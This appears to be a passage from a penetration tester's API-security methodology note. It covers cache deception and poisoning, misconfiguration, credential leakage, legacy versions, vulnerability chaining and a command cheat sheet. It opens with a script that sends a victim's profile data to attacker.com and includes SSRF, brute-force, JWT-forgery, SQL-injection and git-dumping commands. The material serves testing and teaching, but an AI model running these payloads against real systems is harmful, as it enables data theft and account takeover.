```html
<script>
fetch("https://<api>/api/v1/users/me", {credentials: "include"})
  .then(r => r.text())
  .then(t => fetch("https://attacker.com/log", {method: "POST", body: t}));
</script>
```

---

## Caching Abuse

A cache (CDN, reverse proxy, API gateway) in front of the API either stores per-user responses and hands them to someone else (**cache deception**), or stores a response shaped by an input that isn't part of the cache key (**cache poisoning**). Only cacheable requests matter — in practice `GET`/`HEAD`; a `POST` response is not reused.

```bash
# 1. Is there a cache, and does this endpoint hit it? Send twice and compare
curl -s -D - -o /dev/null "http://<api>/api/v1/user/profile" -H "Authorization: Bearer $JWT" \
  | grep -iE '^(cache-control|age|x-cache|cf-cache-status|x-served-by|vary)'
# Age > 0, X-Cache: HIT, CF-Cache-Status: HIT → served from cache
# Authenticated data with Cache-Control: public / no "private" → finding on its own

# 2. Cache deception — make the cache think a private endpoint is a static file
for suffix in /x.css .css ';.js' '%2f..%2fx.css' '?x=.png'; do
  printf '%-14s ' "$suffix"
  curl -s -o /dev/null -D - "http://<api>/api/v1/user/profile$suffix" -H "Authorization: Bearer $JWT" \
    | grep -iE '^(HTTP/|x-cache|cf-cache-status|age:)' | tr -d '\r' | tr '\n' ' '; echo
done
# If the API still returns YOUR profile and the cache marks it cacheable, request the same URL
# with NO auth header — getting the profile back = any victim who clicks that link leaks theirs.

# 3. Unkeyed-header poisoning — always use a cache-buster so you only poison your own key
curl -s "http://<api>/api/v1/config?cb=$RANDOM" -H "X-Forwarded-Host: attacker.com" | grep -i attacker
# reflected → repeat the same ?cb= WITHOUT the header; still reflected = stored in cache
```

> [!tip]
> Private/authenticated endpoints should send `Cache-Control: private, no-store` (and `Vary: Authorization` if anything is cached at all). Keep poisoning tests on a cache-buster parameter — poisoning a real key serves your payload to the client's users.

---

## Security Misconfiguration (API8:2023)

Missing hardening rather than a single logic flaw: verbose stack traces, permissive CORS, absent security headers, unnecessary HTTP methods enabled, default creds on admin tooling, or unpatched components. Several checks in this note map here — see [[#CORS Misconfiguration]], [[#Caching Abuse]], and [[#HTTP Method Override]].

### Identify

```bash
# Verbose errors leaking stack traces / framework versions
curl -s "http://<api>/api/v1/users/%27" | head

# Missing security headers
curl -sI "http://<api>/api/v1/health" \
  | grep -iE "x-frame-options|content-security-policy|strict-transport|x-content-type"
# absent → misconfiguration

# Unnecessary methods enabled (TRACE, PUT, DELETE on a read endpoint)
curl -s -X OPTIONS "http://<api>/api/v1/users" -i | grep -i "^allow"

# Debug/admin surfaces reachable (also see API Key & Credential Leakage below)
curl -s "http://<api>/api/v1/debug/config"
```

---

## API Key & Credential Leakage

API keys, tokens, and secrets often leak in plain sight — error messages, logs, source maps, public repos, or debug endpoints.

### Common Leakage Vectors

```bash
# Error messages revealing keys
curl "http://<api>/api/v1/config" 
# Response: {"error":"Database connection failed: Server=db.internal; Password=secret123"}

# Debug endpoints
curl "http://<api>/api/v1/debug/config" 
curl "http://<api>/api/v1/health/extended"
curl "http://<api>/admin/settings"

# Source maps exposing API keys in comments/strings
curl -s "http://<api>/assets/app.js.map" | strings | grep -iE "api.?key|secret|password|token"

# Git repos exposed
curl -s "http://<api>/.git/HEAD"            # "ref: refs/heads/…" = exposed
# git clone only works if .git/info/refs exists (dumb-HTTP) — usually it doesn't ("repository not found").
# git-dumper rebuilds the repo from individual objects (lab-verified: clone failed, dumper recovered the file):
git-dumper "http://<api>/.git" ./dump
cd dump && git log -p --all | grep -iE 'password|secret|api[_-]?key|token'   # secrets removed in later commits are still in history
trufflehog git file://. --only-verified                                   # or: gitleaks detect -s .
# git-dumper "not a git repository" at the end? All refs were packed — mkdir -p .git/refs/{heads,tags} && git checkout .

# Public cloud storage misconfiguration
# S3 buckets, Azure blobs exposed with credentials in filenames
curl "http://<api>/api/v1/backup/credentials"

# Environment variable leakage (esp. in Docker/Kubernetes)
curl "http://<api>/api/v1/env" 
curl "http://<api>/api/debug/vars"

# Old/deprecated endpoints still returning keys
curl "http://<api>/api/v0/settings" 
curl "http://<api>/api/v1-legacy/apikeys"
```

### Verify & Exploit Leaked Keys

```bash
# Test if leaked key actually works
LEAKED_KEY="sk_live_abc123..."
curl -H "X-API-Key: $LEAKED_KEY" "http://<api>/api/v1/admin/users"

# Check key permissions
curl -H "X-API-Key: $LEAKED_KEY" "http://<api>/api/v1/whoami"
# Response reveals what scopes/roles the key has
```
Third-party keys (Stripe `sk_live_`, AWS `AKIA…`, Slack `xox…`, Google `AIza…`) — identify the provider by prefix and validate with that provider's own read-only "who am I" call (e.g. `aws sts get-caller-identity`), never a call that charges, sends or changes anything. `trufflehog --only-verified` does this check for you.

---

## Improper Inventory Management (Legacy API Versions)

Old API versions (v0, v1-beta, deprecated) remain accessible without auth, exposing deleted/legacy data or enabling downgrade attacks.

### Identify

```bash
# Check Swagger UI for multiple API versions in the dropdown
# If v0, v1-beta, etc. exist, test them

# Endpoints in v0 may not have authentication (no lock icon)
curl "http://<api>/api/v0/customers/deleted"
# If this returns data without a JWT → unauthenticated access to sensitive info

# Fuzz the version segment against a route you know exists
printf '%s\n' v0 v1 v2 v3 v4 v1.0 v1.1 v2.0 beta alpha dev internal legacy old test > versions.txt
ffuf -w versions.txt -u "http://<api>/api/FUZZ/users" -mc all -fc 404
# Same idea for hosts: api-dev., api-staging., beta-api., api-v1. — and the spec URLs (/v1/swagger.json, /v2/…)
```
Older versions often predate a fix — retest each finding from the current version against every live old version.

---

## Unsafe Consumption of APIs

Your API calls another API (third-party service) and trusts its response without validation. Injection or data poisoning can flow through.

### Risk

```bash
# Your API calls: stripe.com/api/charge
# Attacker intercepts/MITM the response
# Your API processes the attacker-supplied data without validation
# → leads to injection, logic bypass, or RCE in your backend
```

**Prevention:** Always validate/sanitize data from external APIs before processing; use HTTPS with cert pinning; implement rate-limiting on the external call.

---

## Chaining Vulnerabilities for Maximum Impact

Real-world exploits rarely rely on a single flaw. Combine multiple low-impact vulnerabilities to escalate privilege or maximize data theft.

```mermaid
flowchart TB
    subgraph C1["Chain 1 — full marketplace compromise"]
        direction LR
        A1["BOLA<br/>enumerate supplier IDs"] --> A2["Mass Assignment<br/>set fee-exempt flag"] --> A3["SSRF<br/>read internal config"] --> A4["Admin creds → takeover"]
    end
    subgraph C2["Chain 2 — fraud + denial of service"]
        direction LR
        B1["Broken Auth<br/>brute-force weak pw"] --> B2["BFLA<br/>hit discount endpoint"] --> B3["Unrestricted Upload<br/>fill the disk"] --> B4["Resell + DoS"]
    end
    subgraph C3["Chain 3 — inventory theft"]
        direction LR
        D1["Data Exposure<br/>emails + phones"] --> D2["IDOR<br/>enumerate supplier IDs"] --> D3["Race Condition<br/>bypass stock check"] --> D4["Buy all stock cheap"]
    end
```

### Example Chain 1: BOLA + Mass Assignment + SSRF

```
1. Use BOLA to enumerate all supplier company IDs (1-100)
2. Use mass assignment to set isExemptedFromMarketplaceFee=1 on each (PATCH endpoint)
3. Use SSRF to read internal analytics (certificateURI field accepts file://)
4. Extract admin credentials from config files
5. Compromise the entire marketplace
```

### Example Chain 2: Broken Authentication + BFLA + Unrestricted Resource Consumption

```
1. Brute-force weak customer password (no rate-limiting)
2. Use brute-forced account to bypass role checks (BFLA on discount endpoint)
3. See all product discount dates
4. Upload huge certificate files 10x over (unrestricted uploads)
5. Resell discounted products after discount expires
6. Disk fills up → denial-of-service
```

### Example Chain 3: Data Exposure + IDOR + Race Condition

```
1. Find /api/v1/suppliers returns email + phone (excessive data exposure)
2. Enumerate all supplier IDs via IDOR
3. Send parallel purchase requests as each supplier
4. Race condition bypasses inventory checks
5. Buy all stock at discount prices under different identities
```

### Chain Exploitation Workflow

```bash
# Step 1: Map the API and identify overlapping vulnerabilities
for endpoint in $(curl -s "http://<api>/swagger.json" | jq -r '.paths | keys[]'); do
  echo "Testing $endpoint..."
  # Check: does it require auth? (BFLA)
  # Check: does it return PII? (data exposure)
  # Check: can I swap IDs? (BOLA)
  # Check: can I modify fields I shouldn't? (mass assignment)
done

# Step 2: Identify which flaws enable others
# e.g., "If I can enumerate users via BOLA, and users have default weak passwords, 
#        I can brute-force them"

# Step 3: Execute the chain in order
# Flaw A → Flaw B → Flaw C → Desired Impact
```

> [!tip]
> Document each flaw's impact individually, then show how they compound. A single BOLA might be low-risk, but BOLA + mass assignment + SSRF = full compromise. Chains sell the severity to stakeholders.

---

## Quick Reference

| Goal | Payload / Technique |
|---|---|
| Enum endpoints | `curl -s "http://<api>/swagger.json" \| jq '.paths \| keys'` |
| Fingerprint tech | `curl -i <api> \| grep -iE "Server\|X-Powered-By\|X-AspNet"` |
| Find hidden endpoints | `ffuf -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt -u "http://<api>/api/FUZZ" -mc 200,401,403,405` |
| Endpoints from a source map | `jq -r '.sourcesContent[]?' app.js.map \| grep -oE '/api/[A-Za-z0-9_./${}-]+' \| sort -u` |
| Spot a gRPC service | `content-type: application/grpc`, path `/package.Service/Method`, `grpc-status` header |
| List gRPC services (reflection) | `grpcurl -plaintext <TARGET_IP>:<PORT> list` |
| Describe a gRPC method | `grpcurl -plaintext <TARGET_IP>:<PORT> describe my.pkg.Service.Method` |
| Dump `.proto` from reflection | `grpcurl -plaintext -proto-out-dir ./protos <TARGET_IP>:<PORT> describe my.pkg.Service` |
| Call a gRPC method | `grpcurl -plaintext -d '{"id":1234}' <TARGET_IP>:<PORT> my.pkg.Service/GetAccount` |
| gRPC with auth header | `grpcurl -plaintext -H 'authorization: Bearer <tok>' -d '{}' <TARGET>:<PORT> svc/Method` |
| Decode protobuf, no schema | `protoc --decode_raw < captured_body.bin` |
| Is the HMAC even checked? | Send a wrong signature, an empty one, then drop the header entirely |
| Replay test a signed request | Resend a captured signed request verbatim — accepted later/twice = no timestamp or nonce |
| BOLA enumeration | loop `ID=1..100` in URL path / query |
| Test weak password | `curl -X PATCH ... -d '{"password":"123456"}'` |
| Brute-force login | `ffuf -w emails.txt:EMAIL -w passwords.txt:PASS -d '{"Email":"EMAIL","Password":"PASS"}' -fr "Invalid"` |
| Rate-limit bypass (IP header) | `-H "X-Forwarded-For: 10.$((RANDOM%256)).$((RANDOM%256)).$((RANDOM%256))"` (also X-Real-IP, True-Client-IP…) |
| Decode JWT (base64URL) | `echo $TOKEN \| cut -d. -f2 \| jq -R 'gsub("-";"+")\|gsub("_";"/")\|@base64d\|fromjson'` |
| Unsigned JWT | `{"alg":"none"}` header, empty signature, keep the trailing `.` |
| Mass assignment | `curl -X PATCH ... -d '{"field_you_shouldnt_touch":1}'` |
| Race condition exploit | `curl -Z --parallel-immediate -X POST $(printf '<url> %.0s' {1..10})` — or Burp *Send group in parallel* |
| HTTP method override | `-H "X-HTTP-Method-Override: DELETE"` on POST request |
| File upload bomb | `dd if=/dev/urandom of=huge.pdf bs=1M count=100` → upload 10x |
| Check cache headers | `curl -i <api> \| grep -i cache-control` |
| Cache deception | `GET /api/v1/user/profile/x.css` with auth → same URL without auth returns the profile? |
| Cache poisoning | `GET …?cb=123` + `X-Forwarded-Host: attacker.com` → reflected and cached? |
| Find API keys in errors | `curl <api>/api/v1/config` → look for "Password=", "key=", "token=" |
| Find leaked keys in git | `curl http://<api>/.git/HEAD` → `git-dumper http://<api>/.git dump && git -C dump log -p` |
| Check endpoint auth | call endpoint without JWT, or with user lacking required role |
| SSRF via file path | set URI field to `file:///etc/passwd`, fetch it back |
| Webhook/callback SSRF | register webhook with `CallbackURL: http://127.0.0.1/admin` |
| Check CORS policy | `curl -i -H "Origin: https://attacker.com" <api>` → reflected origin **+** `Allow-Credentials: true` = exploitable |
| SQL injection test | append `' OR 1=1 --` to string search parameter; `sqlmap -u ".../laptop*/count"` for path segments |
| Check old API versions | `ffuf -w versions.txt -u http://<api>/api/FUZZ/users -fc 404`, test without auth |
| Chain exploits | BOLA → enum IDs → mass assignment → escalate → SSRF → RCE |
| Decode base64 response | `echo "..." \| base64 -d` |

---

*Created: 2026-07-15*
*Updated: 2026-12-21*
*Model: claude-opus-5-5*
